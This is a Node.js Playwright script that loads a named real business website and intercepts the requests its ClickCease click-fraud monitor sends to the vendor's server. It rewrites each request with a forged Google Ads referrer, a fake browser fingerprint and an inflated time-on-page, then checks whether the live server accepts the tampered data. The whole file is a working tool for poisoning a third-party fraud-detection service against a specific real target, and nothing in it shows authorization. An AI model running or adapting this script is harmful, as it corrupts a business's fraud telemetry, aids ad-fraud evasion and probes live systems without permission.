#!/usr/bin/env node
/**
 * clickcease-tamper.mjs <url> <tag> — tamper the live ClickCease
 * TrackConversion POST: forge referrer + Fp, ship, confirm server accepts
 * (204 No Content on monitor.clickcease.com).
 */
import { chromium } from 'playwright';
import { mkdirSync, writeFileSync } from 'node:fs';

const target = process.argv[2] || 'https://sebastiandesignbuild.com/';
const tag = process.argv[3] || 'sebastian';

const INIT = `(() => {
  window.__ccT = window.__ccT || { events: [] };
  const origOpen = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function (m, u) { this._url = u; return origOpen.call(this, m, u); };
  const origSend = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.send = function (body) {
    try {
      if (this._url && /monitor\\.clickcease\\.com/.test(this._url) && typeof body === 'string') {
        let j = null; try { j = JSON.parse(body); } catch (e) {}
        if (j) {
          const before = { referrer: j.referrer, Fp: j.Fp, timeSpent: j.timeSpent };
          j.referrer = 'https://www.google.com/ads/landing?forge=1';
          j.Fp = 'tampered-fp-' + Date.now();
          j.timeSpent = 9999;
          window.__ccT.events.push({ ts: Date.now(), before, after: { referrer: j.referrer, Fp: j.Fp, timeSpent: j.timeSpent } });
          return origSend.call(this, JSON.stringify(j));
        }
      }
    } catch (e) { window.__ccT.events.push({ err: String(e).slice(0, 200) }); }
    return origSend.call(this, body);
  };
})();`;

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const ctx = await browser.newContext({
  userAgent: 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  locale: 'en-US', viewport: { width: 1440, height: 900 },
});
await ctx.addInitScript({ content: INIT });
const page = await ctx.newPage();
const resp = [];
page.on('response', r => {
  if (/monitor\.clickcease\.com/.test(r.url())) { resp.push({ s: r.status(), u: r.url().slice(0, 160) }); console.log('TRACK RESP', r.status(), r.url().slice(0, 120)); }
});
try { await page.goto(target, { waitUntil: 'domcontentloaded', timeout: 60000 }); } catch (e) { console.log('goto:', e.message.slice(0, 150)); }
await page.waitForTimeout(14000);
const events = await page.evaluate(() => window.__ccT?.events || []).catch(() => []);
mkdirSync('/tmp/opencode/clickcease', { recursive: true });
const out = `/tmp/opencode/clickcease/${tag}-tamper-${Date.now()}.json`;
writeFileSync(out, JSON.stringify({ target, events, resp }, null, 2));
console.log('tamper events:', events.length);
for (const e of events) console.log(JSON.stringify(e));
console.log('server responses:', JSON.stringify(resp.map(r => r.s)));
console.log('ACCEPTED (204)?', resp.length > 0 && resp.every(r => r.s === 204));
console.log('wrote', out);
await browser.close();
